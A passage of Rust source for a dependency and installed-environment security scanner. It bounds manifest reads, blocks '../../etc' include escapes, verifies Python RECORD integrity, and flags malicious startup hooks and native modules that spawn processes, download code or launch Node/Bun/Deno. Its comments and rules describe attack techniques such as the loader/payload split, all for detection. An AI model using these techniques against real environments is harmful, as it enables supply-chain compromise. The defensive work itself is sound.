            kind: crate::scan::CoverageGapKind::EntryCountCapped,
            sha256: None,
        });
    }

    if declared.is_empty() && manifest_labels.is_empty() {
        notes.push(ScanNote {
            manifest: None,
            note: "no installed-tree packages found under the scan root (looked for \
                   node_modules/, site-packages/, vendor/ for Go modules, and Cargo.lock)."
                .to_string(),
        });
    }

    (manifest_labels, declared, gaps)
}

/// Parse one [`DiscoveredManifest`] into `out`, recording a note on any read
/// or parse failure so a partly-broken project still reports.
// One manifest, one call site: the extra parameters are the per-scan
// budgets and sinks the parser reports through.
#[allow(clippy::too_many_arguments)]
fn parse_one_manifest(
    manifest: &DiscoveredManifest,
    rel: &str,
    out: &mut Vec<(DeclaredDependency, String)>,
    notes: &mut Vec<ScanNote>,
    budget: &mut ScanReadBudget,
    gaps: &mut Vec<crate::scan::CoverageGap>,
    includes_resolved: &mut usize,
    canonical_root: Option<&Path>,
    include_depth: usize,
) {
    use crate::scan::{CoverageGap, CoverageGapKind};
    // The aggregate byte budget (repo-0277) is charged before every read so a
    // padded repository becomes a coverage gap instead of an OOM.
    if budget.exhausted() {
        if !budget.exhausted_reported {
            budget.exhausted_reported = true;
            notes.push(ScanNote {
                manifest: Some(rel.to_string()),
                note: format!(
                    "the aggregate manifest read budget ({MAX_SCAN_READ_BYTES} bytes) is \
                     exhausted — this and later manifests were not read.",
                ),
            });
        }
        gaps.push(CoverageGap {
            location: crate::location::SubjectLocation::installed(&manifest.path),
            kind: CoverageGapKind::Truncated,
            sha256: None,
        });
        return;
    }
    // Bounded read through a single open handle (repo-0277): the per-file cap
    // is enforced DURING the read, never by a metadata-then-read race.
    let text = match read_manifest_bounded(&manifest.path) {
        Ok(t) => {
            budget.charge(t.len() as u64);
            t
        }
        Err(BoundedReadError::Oversized) => {
            notes.push(ScanNote {
                manifest: Some(rel.to_string()),
                note: format!(
                    "manifest exceeds the per-file cap of {MAX_MANIFEST_BYTES} bytes; \
                     its dependencies were not assessed.",
                ),
            });
            gaps.push(CoverageGap {
                location: crate::location::SubjectLocation::installed(&manifest.path),
                kind: CoverageGapKind::Oversized,
                sha256: None,
            });
            return;
        }
        Err(BoundedReadError::Io) => {
            notes.push(ScanNote {
                manifest: Some(rel.to_string()),
                note: "could not read manifest.".to_string(),
            });
            gaps.push(CoverageGap {
                location: crate::location::SubjectLocation::installed(&manifest.path),
                kind: CoverageGapKind::Unreadable,
                sha256: None,
            });
            return;
        }
    };
    let details = match parse_manifest_detailed(manifest.kind, &text) {
        None => {
            notes.push(ScanNote {
                manifest: Some(rel.to_string()),
                note: format!(
                    "the {} manifest could not be parsed (malformed JSON / TOML) — \
                     its dependencies were not assessed.",
                    manifest.kind.label()
                ),
            });
            return;
        }
        Some(details) => details,
    };
    if details.deps.is_empty() && details.includes.is_empty() {
        notes.push(ScanNote {
            manifest: Some(rel.to_string()),
            note: "the manifest parsed but declares no dependencies.".to_string(),
        });
    }
    for dep in details.deps {
        out.push((dep, rel.to_string()));
    }
    // Direct URL/VCS sources (repo-0275) are not registry-verifiable: each one
    // is an explicit coverage note even when its package name was assessed.
    if !details.unsupported_sources.is_empty() {
        notes.push(ScanNote {
            manifest: Some(rel.to_string()),
            note: format!(
                "{} direct URL/VCS dependenc{} cannot be registry-verified (e.g. `{}`); \
                 review their provenance manually.",
                details.unsupported_sources.len(),
                if details.unsupported_sources.len() == 1 {
                    "y"
                } else {
                    "ies"
                },
                details.unsupported_sources[0],
            ),
        });
    }
    // Resolve `-r`/`--requirement` includes (repo-0275) relative to the
    // including manifest's directory, contained under the verified scan root,
    // with hard depth and count caps so include bombs/cycles are rejected.
    for include in &details.includes {
        if include_depth >= MAX_REQUIREMENTS_INCLUDE_DEPTH
            || *includes_resolved >= MAX_REQUIREMENTS_INCLUDES
        {
            notes.push(ScanNote {
                manifest: Some(rel.to_string()),
                note: format!(
                    "requirements include `{include}` was not resolved: the include depth/count \
                     cap was reached; its dependencies were not assessed.",
                ),
            });
            gaps.push(CoverageGap {
                location: crate::location::SubjectLocation::installed(&manifest.path),
                kind: CoverageGapKind::Truncated,
                sha256: None,
            });
            continue;
        }
        let candidate = manifest
            .path
            .parent()
            .unwrap_or_else(|| Path::new("."))
            .join(include);
        // Containment: the canonical include target must stay under the
        // canonical scan root, so a `../../etc/...` or symlink escape is not
        // followed.
        let contained = match (std::fs::canonicalize(&candidate), canonical_root) {
            (Ok(resolved), Some(root)) => resolved.starts_with(root),
            (Ok(_), None) => true,
            (Err(_), _) => false,
        };
        if !contained {
            notes.push(ScanNote {
                manifest: Some(rel.to_string()),
                note: format!(
                    "requirements include `{include}` escapes the scan root or does not \
                     exist; it was not followed.",
                ),
            });
            continue;
        }
        *includes_resolved += 1;
        let include_manifest = DiscoveredManifest {
            path: candidate,
            kind: ManifestKind::PyRequirementsTxt,
        };
        let include_rel = format!("{rel} -> {include}");
        parse_one_manifest(
            &include_manifest,
            &include_rel,
            out,
            notes,
            budget,
            gaps,
            includes_resolved,
            canonical_root,
            include_depth + 1,
        );
    }
}

/// Walk `node_modules/` for installed npm packages, handling both bare and
/// scoped (`@scope/<pkg>`) layouts.
fn walk_node_modules(
    root: &Path,
    cap: usize,
    declared: &mut Vec<(DeclaredDependency, String)>,
    manifest_labels: &mut Vec<String>,
    truncated_at: &mut Option<usize>,
    label_for: &dyn Fn(&Path) -> String,
) {
    let mut entries: Vec<PathBuf> = std::fs::read_dir(root)
        .map(|rd| {
            rd.filter_map(Result::ok)
                .map(|e| e.path())
                .filter(|p| p.is_dir())
                .collect()
        })
        .unwrap_or_default();
    entries.sort();
    for entry in entries {
        if truncated_at.is_some() {
            return;
        }
        let dir_name = match entry.file_name().and_then(|n| n.to_str()) {
            Some(n) => n,
            None => continue,
        };
        if dir_name == ".bin" || dir_name == ".cache" {
            continue;
        }
        if dir_name.starts_with('@') {
            // Scoped: recurse one level.
            let mut sub: Vec<PathBuf> = std::fs::read_dir(&entry)
                .map(|rd| {
                    rd.filter_map(Result::ok)
                        .map(|e| e.path())
                        .filter(|p| p.is_dir())
                        .collect()
                })
                .unwrap_or_default();
            sub.sort();
            for s in sub {
                if truncated_at.is_some() {
                    return;
                }
                read_node_package(&s, cap, declared, manifest_labels, truncated_at, label_for);
            }
        } else {
            read_node_package(
                &entry,
                cap,
                declared,
                manifest_labels,
                truncated_at,
                label_for,
            );
        }
    }
}

/// Read one installed npm package's `package.json` and emit a single
/// [`DeclaredDependency`] for that package (NOT its sub-dependencies — each
/// installed package is itself one entry).
fn read_node_package(
    pkg_dir: &Path,
    cap: usize,
    declared: &mut Vec<(DeclaredDependency, String)>,
    manifest_labels: &mut Vec<String>,
    truncated_at: &mut Option<usize>,
    label_for: &dyn Fn(&Path) -> String,
) {
    if declared.len() >= cap {
        *truncated_at = Some(cap);
        return;
    }
    let manifest = pkg_dir.join("package.json");
    if !manifest.is_file() {
        return;
    }
    let Ok(text) = std::fs::read_to_string(&manifest) else {
        return;
    };
    let Ok(json) = serde_json::from_str::<serde_json::Value>(&text) else {
        return;
    };
    let name = json
        .get("name")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty() && is_plausible_package_name(s));
    let Some(name) = name else { return };
    let version = json
        .get("version")
        .and_then(|v| v.as_str())
        .map(str::to_string)
        .filter(|s| !s.is_empty());
    let label = label_for(&manifest);
    manifest_labels.push(label.clone());
    declared.push((
        DeclaredDependency {
            name: name.to_string(),
            alias: None,
            ecosystem: Ecosystem::Npm,
            // An installed package reports its own concrete version.
            version: lock_version_intent(version),
            dev: false,
        },
        label,
    ));
}

/// Find `site-packages` directories under `root` (well-defined venv layouts,
/// so the walk is not bounded further).
fn find_site_packages_dirs(root: &Path) -> Vec<PathBuf> {
    let mut found: Vec<PathBuf> = Vec::new();
    // <root>/site-packages and the Windows-venv <root>/Lib/site-packages.
    let candidates: Vec<PathBuf> = vec![
        root.join("site-packages"),
        root.join("Lib").join("site-packages"),
    ];
    for c in candidates {
        if c.is_dir() {
            found.push(c);
        }
    }
    // <root>/lib/python*/site-packages
    let lib = root.join("lib");
    if lib.is_dir() {
        if let Ok(rd) = std::fs::read_dir(&lib) {
            let mut subs: Vec<PathBuf> = rd
                .filter_map(Result::ok)
                .map(|e| e.path())
                .filter(|p| {
                    p.is_dir()
                        && p.file_name()
                            .and_then(|n| n.to_str())
                            .is_some_and(|n| n.starts_with("python"))
                })
                .collect();
            subs.sort();
            for s in subs {
                let sp = s.join("site-packages");
                if sp.is_dir() {
                    found.push(sp);
                }
            }
        }
    }
    found
}

/// Walk a `site-packages` directory for `*.dist-info/METADATA` entries.
fn walk_site_packages(
    root: &Path,
    cap: usize,
    declared: &mut Vec<(DeclaredDependency, String)>,
    manifest_labels: &mut Vec<String>,
    truncated_at: &mut Option<usize>,
    label_for: &dyn Fn(&Path) -> String,
) {
    let mut entries: Vec<PathBuf> = std::fs::read_dir(root)
        .map(|rd| {
            rd.filter_map(Result::ok)
                .map(|e| e.path())
                .filter(|p| {
                    // Case-INsensitive `.dist-info` match: on a case-insensitive filesystem a
                    // distribution installed as `Foo-1.0.DIST-INFO` still imports, so a
                    // case-sensitive suffix check would skip enumerating it and its name/version
                    // would never be matched against the threat DB.
                    p.is_dir()
                        && p.file_name()
                            .and_then(|n| n.to_str())
                            .is_some_and(|n| n.to_ascii_lowercase().ends_with(".dist-info"))
                })
                .collect()
        })
        .unwrap_or_default();
    entries.sort();
    for dist_info in entries {
        if truncated_at.is_some() {
            return;
        }
        if declared.len() >= cap {
            *truncated_at = Some(cap);
            return;
        }
        let metadata = dist_info.join("METADATA");
        if !metadata.is_file() {
            continue;
        }
        let Some((name, version)) = read_dist_info_metadata(&metadata) else {
            continue;
        };
        let label = label_for(&metadata);
        manifest_labels.push(label.clone());
        declared.push((
            DeclaredDependency {
                name,
                alias: None,
                ecosystem: Ecosystem::PyPI,
                // An installed distribution reports its own concrete version.
                version: lock_version_intent(version),
                dev: false,
            },
            label,
        ));
    }
}

/// Parse a PEP 566 METADATA file's `Name:` and `Version:` headers, reusing the
/// shared header loop in [`crate::artifact::wheel::parse_metadata_headers`] so the
/// installed-tree scan and the artifact parsers cannot drift on what a
/// name/version is. The extra `is_plausible_package_name` gate is specific to the
/// scan (it filters a junk `Name:` out of the dependency list); a name that fails
/// it is dropped here, yielding `None`.
fn read_dist_info_metadata(path: &Path) -> Option<(String, Option<String>)> {
    // No-follow, like every other `.dist-info` read: a planted METADATA symlink must
    // not be followed out of the environment (std::fs::read_to_string follows links).
    let bytes = crate::util::read_text_no_follow_capped(path, 4 * 1024 * 1024).ok()?;
    let text = String::from_utf8(bytes).ok()?;
    let (name, version) = crate::artifact::wheel::parse_metadata_headers(&text)?;
    if !is_plausible_package_name(&name) {
        return None;
    }
    Some((name, version))
}

// ---------------------------------------------------------------------------
// B5 installed-distribution integrity
// ---------------------------------------------------------------------------

/// One normalized installed path owned by two or more distributions, for the
/// serialized report. The cross-distribution loader/payload split surfaces as a
/// duplicate-ownership here.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct DuplicateOwnership {
    /// The normalized installed path both distributions claim.
    pub path: String,
    /// The names of the distributions that both list `path` in their RECORD.
    pub owners: Vec<String>,
}

/// B5 installed-distribution integrity over one or more `site-packages` roots.
/// Carries the per-root coverage and the granular integrity signals; the
/// correlation into the single user-facing
/// [`RuleId::PythonInstalledIntegrityViolation`] finding is
/// [`InstalledIntegrityReport::correlated_findings`]. Serialized onto
/// [`EcosystemScanReport`] only in `--installed` mode.
#[derive(Debug, Clone, Default, Serialize)]
pub struct InstalledIntegrityReport {
    /// The `site-packages` roots that were scanned (root-relative-ish display
    /// strings).
    pub site_packages_roots: Vec<String>,
    /// How many installed distributions had their RECORD verified.
    pub distributions_checked: usize,
    /// How many distributions had NO RECORD (a coverage gap, not a violation).
    pub records_missing: usize,
    /// How many RECORD-listed files did not match their on-disk bytes.
    pub hash_mismatches: usize,
    /// Paths owned by more than one distribution (the duplicate-ownership / cross-
    /// distribution split).
    pub duplicate_owned_paths: Vec<DuplicateOwnership>,
    /// `sitecustomize.py`/`usercustomize.py` files present at a site root but
    /// owned by no installed distribution's RECORD (an unowned startup hook: the
    /// strongest B5 corroborator).
    pub unowned_startup_hooks: Vec<String>,
    /// Startup-execution inventory present at a site root (`.pth`/`.start`/
    /// `.egg-link`). INVENTORY only in B5: these are recorded for the B6 startup
    /// analyzer and are NOT a standalone finding here.
    pub startup_inventory: Vec<String>,
    /// Every granular signal collected (RECORD mismatch, duplicate-owned,
    /// sitecustomize-unowned), the evidence the correlation lists.
    pub signals: Vec<crate::artifact::ArtifactSignal>,
    /// B6: the granular startup-hook EXECUTION signals collected while reading the
    /// inventoried `.pth`/`.start`/`sitecustomize.py`/`usercustomize.py` bodies (an
    /// executing non-template line, a subprocess spawn, a network download, a
    /// `sys.path` search, obfuscated content, or an untrusted path addition).
    /// Correlated into the two startup-hook findings, kept separate from the B5
    /// integrity `signals` so the two correlations do not interfere.
    pub startup_signals: Vec<crate::artifact::ArtifactSignal>,
    /// B6: the execution edges discovered from startup hooks (a hook imports a
    /// module / launches a runtime). Carried for the JSON report and the
    /// cross-runtime correlation.
    pub startup_execution_edges: Vec<crate::artifact::ExecutionEdge>,
    /// B6: `true` when at least one inventoried startup hook launches a different
    /// language runtime (Bun/Node/Deno) at interpreter start, the Critical
    /// cross-runtime case.
    pub startup_cross_runtime: bool,
    /// B7: how many native modules (`.so`/`.pyd`/`.dylib`/`.node`) under the
    /// site-packages roots were triaged.
    pub native_modules_triaged: usize,
    /// B7: the granular native-triage signals collected (native-module presence, a
    /// native execution entry, a danger capability, corroboration). Correlated into
    /// the `NativeImportExecutionChain` findings, kept separate from the B5/B6
    /// signal sets so the three correlations do not interfere.
    pub native_signals: Vec<crate::artifact::ArtifactSignal>,
    /// B7: the execution edges discovered from native modules (a module's init
    /// triggers a sibling payload / launches a runtime). Carried for the JSON report.
    pub native_execution_edges: Vec<crate::artifact::ExecutionEdge>,
    /// B7: the correlated native findings (each a Critical
    /// `NativeImportExecutionChain`). Built during the native walk because the
    /// per-module conjunction is decided per member; folded into the verdict by
    /// [`InstalledIntegrityReport::native_correlated_findings`].
    #[serde(skip)]
    pub native_findings: Vec<Finding>,
}

impl InstalledIntegrityReport {
    /// Whether any integrity SIGNAL was recorded (a missing RECORD on its own is
    /// not a signal: it is a coverage gap counted in `records_missing`).
    fn has_signal(&self) -> bool {
        !self.signals.is_empty()
    }

    /// Correlate the granular signals into AT MOST ONE user-facing
    /// [`RuleId::PythonInstalledIntegrityViolation`] finding (cross-cutting
    /// invariant 1: few user-facing findings, detail carried as signals). Returns
    /// an empty vec when there is no signal.
    ///
    /// Severity is Medium by default (installed-environment drift is common). It
    /// rises to High ONLY with corroboration B5 can establish: an UNOWNED startup
    /// hook (`sitecustomize.py`/`usercustomize.py` owned by no distribution),
    /// which the plan lists as a High corroborator. A strict integrity policy
    /// further upgrades the ACTION to Block via `action_overrides`, applied by
    /// `finalize_static_verdict`; this function does not itself force Block.
    fn correlated_findings(&self, _policy: &crate::policy::Policy) -> Vec<Finding> {
        if !self.has_signal() {
            return Vec::new();
        }

        // Corroboration: an unowned startup hook elevates the default Medium to
        // High (a hook that executes at every interpreter start and belongs to no
        // package is the serious case; a bare RECORD mismatch in a possibly
        // conda/distro/editable tree is not, by itself).
        let corroborated = !self.unowned_startup_hooks.is_empty();
        let severity = if corroborated {
            Severity::High
        } else {
            Severity::Medium
        };

        // Build a compact evidence list from the distinct signal kinds, plus the
        // concrete offending items, so the single finding names what it correlated.
        let mut evidence: Vec<Evidence> = Vec::new();
        let kinds = self.distinct_signal_kinds();
        evidence.push(Evidence::Text {
            detail: format!("correlated integrity signals: {}", kinds.join(", ")),
        });
        for hook in &self.unowned_startup_hooks {
            evidence.push(Evidence::Text {
                detail: format!("unowned startup hook: {hook}"),
            });
        }
        for dup in &self.duplicate_owned_paths {
            evidence.push(Evidence::Text {
                detail: format!(
                    "path '{}' owned by multiple distributions: {}",
                    dup.path,
                    dup.owners.join(", ")
                ),
            });
        }
        if self.hash_mismatches > 0 {
            evidence.push(Evidence::Text {
                detail: format!(
                    "{} RECORD hash mismatch(es) against on-disk bytes",
                    self.hash_mismatches
                ),
            });
        }

        let title = if corroborated {
            "Installed Python environment integrity violation (unowned startup hook)".to_string()
        } else {
            "Installed Python environment integrity violation".to_string()
        };
        let description = format!(
            "The installed environment failed an integrity check: {}. Installed-environment \
             drift is common (conda, distro packaging, build instrumentation, editable \
             installs), so this is Medium by default and only rises with corroboration such \
             as an unowned startup hook. Review the named files and reinstall affected \
             distributions from a trusted source; set a strict integrity policy \
             (action_overrides) to block on this.",
            kinds.join(", ")
        );

        vec![Finding {
            rule_id: RuleId::PythonInstalledIntegrityViolation,
            severity,
            title,
            description,
            evidence,
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        }]
    }

    /// The distinct signal-kind wire strings present, sorted, for the evidence
    /// summary.
    fn distinct_signal_kinds(&self) -> Vec<String> {
        let mut kinds: BTreeSet<String> = BTreeSet::new();
        for s in &self.signals {
            // The signal kind serializes to its snake_case name.
            if let Ok(serde_json::Value::String(k)) = serde_json::to_value(s.kind) {
                kinds.insert(k);
            }
        }
        kinds.into_iter().collect()
    }

    /// B6: correlate the granular startup-hook signals into AT MOST ONE
    /// [`RuleId::PythonStartupHookSuspicious`] (High) AND/OR AT MOST ONE
    /// [`RuleId::PythonStartupHookCrossRuntime`] (Critical) finding (cross-cutting
    /// invariant 1). Returns an empty vec when no startup signal was recorded.
    ///
    /// Suspicious (High -> Block) requires an EXECUTING, non-template hook line
    /// (`PthExecutableLine`) paired with a danger capability or untrusted path:
    /// a subprocess spawn, a network download, a `sys.path` search, obfuscated
    /// content, or an untrusted path addition. A bare path addition with no
    /// executing line is reported in the JSON inventory but is not, on its own,
    /// promoted to a Block here (it is a lower-confidence signal).
    ///
    /// Cross-runtime (Critical -> Block) fires when a startup hook launches a
    /// different language runtime (Bun/Node/Deno), keyed on the launched RUNTIME
    /// name, not the payload filename, so a rename does not evade.
    fn startup_correlated_findings(&self) -> Vec<Finding> {
        if self.startup_signals.is_empty() {
            return Vec::new();
        }

        let mut findings: Vec<Finding> = Vec::new();
        let kinds: BTreeSet<crate::artifact::ArtifactSignalKind> =
            self.startup_signals.iter().map(|s| s.kind).collect();
        use crate::artifact::ArtifactSignalKind as K;

        // A startup hook must actually EXECUTE for the suspicious finding: a
        // `PthExecutableLine` (or a malformed import-prefixed line) is the proof of
        // execution. A `PthUntrustedPathAddition` alone (a non-executing path-add)
        // is recorded but does not by itself promote to Block.
        let has_executing_line = kinds.contains(&K::PthExecutableLine);
        // Danger is the SINGLE definition in `BodyCapabilities::has_danger()`
        // (subprocess / network / dynamic-code / cross-runtime). Reconstruct the
        // capabilities the recorded signal kinds imply and ask that one method, so
        // this correlation cannot drift from the analyzer's definition (T3.16/T2.11).
        // `sys.path` manipulation (`PthSysPathSearch`) and an untrusted path
        // addition (`PthUntrustedPathAddition`) are EVIDENCE only: they stay in the
        // signal stream but do not, on their own, satisfy the danger precondition,
        // so a legitimate `sitecustomize` doing `sys.path.insert(...)` is not
        // promoted to Block. (Cross-runtime is handled by its own Critical path
        // below; dynamic-code has no standalone signal kind in this correlation.)
        let body_caps = crate::artifact::pth::BodyCapabilities {
            subprocess: kinds.contains(&K::PthSubprocessSpawn),
            network: kinds.contains(&K::PthNetworkDownload),
            sys_path_search: kinds.contains(&K::PthSysPathSearch),
            obfuscated: kinds.contains(&K::StartupHookObfuscated),
            ..Default::default()
        };
        let has_danger = body_caps.has_danger();

        if has_executing_line && has_danger {
            let kind_list = startup_distinct_kind_strings(&self.startup_signals);
            let mut evidence: Vec<Evidence> = Vec::new();
            evidence.push(Evidence::Text {
                detail: format!("correlated startup-hook signals: {}", kind_list.join(", ")),
            });
            // List the concrete offending lines (the executable-line + untrusted
            // path-add signals carry the offending text in their evidence).
            for s in &self.startup_signals {
                if matches!(s.kind, K::PthExecutableLine | K::PthUntrustedPathAddition) {
                    evidence.push(Evidence::Text {
                        detail: s.evidence.clone(),
                    });
                }
            }
            findings.push(Finding {
                rule_id: RuleId::PythonStartupHookSuspicious,
                severity: Severity::High,
                title: "A Python startup hook executes suspicious code at interpreter start"
                    .to_string(),
                description: "An installed startup hook (a .pth import line, a Python 3.15 .start \
                     entry-point file, or a sitecustomize.py/usercustomize.py) executes \
                     suspicious code at every interpreter start. The body pairs an executing, \
                     non-template line with a danger capability (a subprocess spawn, a network \
                     download, a sys.path search, obfuscated content, or an untrusted path \
                     addition). Canonical editable-install and namespace-package bootstraps are \
                     exempt because their complete line matches a known template. Review the named \
                     hook and reinstall its owning distribution from a trusted source."
                    .to_string(),
                evidence,
                human_view: None,
                agent_view: None,
                mitre_id: Some("T1546".to_string()),
                custom_rule_id: None,
            });
        }

        // Cross-runtime: keyed on the recorded flag (set when a hook launches a
        // foreign runtime). This is the Critical case and is independent of the
        // suspicious finding (both can fire; the action is Block either way).
        if self.startup_cross_runtime {
            let mut evidence: Vec<Evidence> = Vec::new();
            evidence.push(Evidence::Text {
                detail: "a startup hook launches a different language runtime \
                         (Bun/Node/Deno) at interpreter start"
                    .to_string(),
            });
            for edge in &self.startup_execution_edges {
                if matches!(
                    edge.trigger,
                    crate::artifact::ExecutionTrigger::CrossRuntimeInvocation
                ) {
                    evidence.push(Evidence::Text {
                        detail: format!("{} -> {} ({})", edge.from, edge.to, edge.mechanism),
                    });
                }
            }
            findings.push(Finding {
                rule_id: RuleId::PythonStartupHookCrossRuntime,
                severity: Severity::Critical,
                title: "A Python startup hook launches a different language runtime".to_string(),
                description:
                    "An installed Python startup hook launches a separate language runtime \
                     (Bun, Node, Deno, npm, or npx) at interpreter start. This is the \
                     cross-distribution \
                     loader/payload split used by the live supply-chain campaign, where a Python \
                     .pth hands execution to a bundled JavaScript payload. The detection keys on \
                     the launched runtime name, not the payload filename, so renaming the script \
                     does not evade it. Treat this as an incident: isolate the environment, rotate \
                     reachable credentials, and reinstall affected distributions from a trusted \
                     source after confirming the upstream artifact is clean."
                        .to_string(),
                evidence,
                human_view: None,
                agent_view: None,
                mitre_id: Some("T1546".to_string()),
                custom_rule_id: None,
            });
        }

        findings
    }

    /// B7: the correlated native findings (each a Critical
    /// `RuleId::NativeImportExecutionChain`). Built during the native walk because
    /// the per-module conjunction (execution entry AND danger capability AND
    /// corroboration) is decided per member; this returns them to fold into the
    /// verdict. Returns a clone so the report keeps its own copy for the JSON view.
    fn native_correlated_findings(&self) -> Vec<Finding> {
        self.native_findings.clone()
    }
}

/// The distinct startup-signal-kind wire strings present, sorted, for evidence.
fn startup_distinct_kind_strings(signals: &[crate::artifact::ArtifactSignal]) -> Vec<String> {
    let mut kinds: BTreeSet<String> = BTreeSet::new();
    for s in signals {
        if let Ok(serde_json::Value::String(k)) = serde_json::to_value(s.kind) {
            kinds.insert(k);
        }
    }
    kinds.into_iter().collect()
}

/// Run the B5 installed-integrity pass over every `site-packages` root under
/// `root`. For each root it builds a duplicate-aware ownership index across all
/// distributions, verifies each distribution's RECORD leniently, and scans the
/// root for unowned `sitecustomize.py`/`usercustomize.py` startup hooks (plus
/// inventories `.pth`/`.start`/`.egg-link` for the later B6 analyzer). Never
/// follows a symlinked final component when reading a file. Best-effort: an
/// unreadable directory contributes nothing rather than failing the scan.
fn collect_installed_integrity(root: &Path, max_entries: usize) -> InstalledIntegrityReport {
    use crate::artifact::record::{
        index_distribution_ownership, verify_installed_record, EnvironmentLayout, FileVerification,
        OwnershipIndex,
    };
    use crate::artifact::{ArtifactSignal, ArtifactSignalKind, EdgeConfidence};
    use crate::location::SubjectLocation;

    let mut report = InstalledIntegrityReport::default();

    for site in find_site_packages_dirs(root) {
        report.site_packages_roots.push(site.display().to_string());
        let layout = EnvironmentLayout::for_site_packages(site.clone());

        // Discover every `.dist-info` in this root and its distribution identity.
        let dist_infos = discover_dist_infos(&site);

        // 1. Ownership index across ALL distributions in this root (duplicate
        //    ownership is what we detect, so it must be cross-distribution).
        let mut index = OwnershipIndex::new();
        for (dist_info, identity) in &dist_infos {
            index_distribution_ownership(dist_info, identity, &mut index);
        }

        // 2. Per-distribution lenient RECORD verification, BOUNDED by `max_entries` (the
        //    caller's --installed scan cap, 0 = unlimited): verification hashes every
        //    RECORD-listed file, so a large environment must not bypass the cap and make
        //    `--installed` unexpectedly expensive. The cheaper ownership index above stays
        //    full so cross-distribution duplicate detection is not weakened.
        let verify_cap = if max_entries == 0 {
            usize::MAX
        } else {
            max_entries
        };
        for (dist_info, identity) in dist_infos.iter().take(verify_cap) {
            let result = verify_installed_record(dist_info, &layout, identity, false);
            report.distributions_checked += 1;
            // An externally-managed distribution (conda / distro-packaged) legitimately
            // diverges from its RECORD (post-install patching), and its integrity is owned
            // by that package manager, not pip's RECORD. Per `externally_managed`'s
            // documented purpose ("avoid over-flagging"), it does NOT feed the integrity
            // violation - otherwise a clean conda env would fire
            // PythonInstalledIntegrityViolation (and Block under a strict action policy).
            // The strong corroborator (an UNOWNED startup hook) is collected separately,
            // so a genuinely-tampered managed package is still caught by that High signal.
            if result.externally_managed {
                continue;
            }
            if result.record_missing {
                report.records_missing += 1;
            }
            for entry in &result.entries {
                if matches!(entry.verification, FileVerification::Mismatch { .. }) {
                    report.hash_mismatches += 1;
                }
            }
            report.signals.extend(result.signals);
        }

        // 3. Duplicate-owned paths -> a signal each.
        for (path, owners) in index.duplicates() {
            let owner_names: Vec<String> = owners.iter().map(|d| d.name.clone()).collect();
            report.duplicate_owned_paths.push(DuplicateOwnership {
                path: path.as_str().to_string(),
                owners: owner_names.clone(),
            });
            report.signals.push(ArtifactSignal {
                kind: ArtifactSignalKind::DuplicateOwnedFile,
                location: SubjectLocation::installed(site.join(path.as_str())),
                evidence: format!(
                    "installed path '{}' is owned by multiple distributions: {}",
                    path,
                    owner_names.join(", ")
                ),
                confidence: EdgeConfidence::Medium,
            });
        }

        // 4. Scan the site root for startup hooks. `sitecustomize.py` /
        //    `usercustomize.py` owned by NO distribution is a corroborating
        //    signal; `.pth`/`.start`/`.egg-link` are INVENTORY (for B6), not a
        //    finding here.
        scan_site_root_startup(&site, &index, &mut report);

        // 5. B7: walk the site root (bounded) for native modules and triage each.
        //    The per-member conjunction (execution entry AND danger capability AND
        //    corroboration) decides whether a Critical NativeImportExecutionChain
        //    finding is produced; an UNOWNED native module strengthens it.
        scan_native_modules(&site, &index, &mut report);
    }

    report
}

/// Maximum native-module body size triaged. A member at or under this is read
/// whole (no-follow) and parsed in full by B7; a larger one is skipped here (the
/// installed walk does not stream above-cap members — that streaming path is
/// exercised through the archive reader's handoff). 64 MiB matches the archive
/// reader's native-parse cap so the two paths agree.
const MAX_NATIVE_MODULE_BYTES: u64 = 64 * 1024 * 1024;

/// Maximum native modules triaged per site-packages root, so a pathological tree
/// with thousands of `.so` files cannot dominate the scan.
const MAX_NATIVE_MODULES_PER_SITE: usize = 4096;

/// Maximum directory depth descended under a site-packages root when collecting
/// native modules (package -> subpackage nesting is shallow in practice).
const MAX_NATIVE_WALK_DEPTH: usize = 12;

/// Maximum TOTAL filesystem entries visited during the native-module walk (across all
/// directories), so a tree padded with non-native files cannot force unbounded
/// read_dir/sort/symlink_metadata work. Far above any real site-packages.
const MAX_NATIVE_WALK_ENTRIES: usize = 100_000;

/// Walk a `site-packages` root for native modules (`.so`/`.dylib`/`.pyd`/`.node`),
/// read each whole (no-follow, capped), build an A4-style buffered handoff, and run
/// B7 triage. Folds the granular native signals, execution edges, and any correlated
/// `NativeImportExecutionChain` finding into `report`. An UNOWNED native module
/// (owned by no distribution's RECORD) is a known-malicious-grade corroborator, so
/// it forces the corroboration leg even without a runtime/sibling/path string.
fn scan_native_modules(
    site: &Path,
    index: &crate::artifact::record::OwnershipIndex,
    report: &mut InstalledIntegrityReport,
) {
    use crate::artifact::archive::NativeMemberHandoff;
    use crate::artifact::native::triage_native;
    use crate::artifact::record::NormalizedInstalledPath;
    use crate::artifact::{ArtifactSignal, ArtifactSignalKind, EdgeConfidence};
    use crate::location::SubjectLocation;
    use crate::util::OpenRegularError;

    // Collect native-module paths via a bounded, iterative (non-recursive) walk so
    // depth and entry count are explicitly capped. We never follow symlinked
    // directories (we only descend real dirs reported by `read_dir`, and the file
    // read is no-follow).
    let mut native_paths: Vec<PathBuf> = Vec::new();
    let mut stack: Vec<(PathBuf, usize)> = vec![(site.to_path_buf(), 0)];
    // Bound the walk by TOTAL filesystem entries visited, not only native hits: an attacker
    // can plant many NON-native files/dirs between hits, so the native-hit cap alone leaves
    // read_dir / sort / symlink_metadata work unbounded. `take(remaining)` also caps the
    // per-directory materialization so one giant directory cannot be fully read into memory.
    let mut entries_visited = 0usize;
    while let Some((dir, depth)) = stack.pop() {
        if native_paths.len() >= MAX_NATIVE_MODULES_PER_SITE
            || entries_visited >= MAX_NATIVE_WALK_ENTRIES
        {
            break;
        }
        let Ok(rd) = std::fs::read_dir(&dir) else {
            continue;
        };
        let remaining = MAX_NATIVE_WALK_ENTRIES.saturating_sub(entries_visited);
        let mut entries: Vec<PathBuf> = rd
            .filter_map(Result::ok)
            .map(|e| e.path())
            .take(remaining)
            .collect();
        entries.sort();
        for entry in entries {
            if native_paths.len() >= MAX_NATIVE_MODULES_PER_SITE
                || entries_visited >= MAX_NATIVE_WALK_ENTRIES
            {
                break;
            }
            entries_visited += 1;
            // `symlink_metadata` does not follow the link, so a symlinked directory is seen as
            // a symlink (is_dir() is false, so we never descend it - no following out of the
            // tree). A native-LOOKING non-directory (regular file OR symlink) IS enqueued: a
            // symlinked `.so`/`.pyd`/`.node` must not be silently skipped. The no-follow capped
            // read below returns NotRegularFile for the symlink and records a
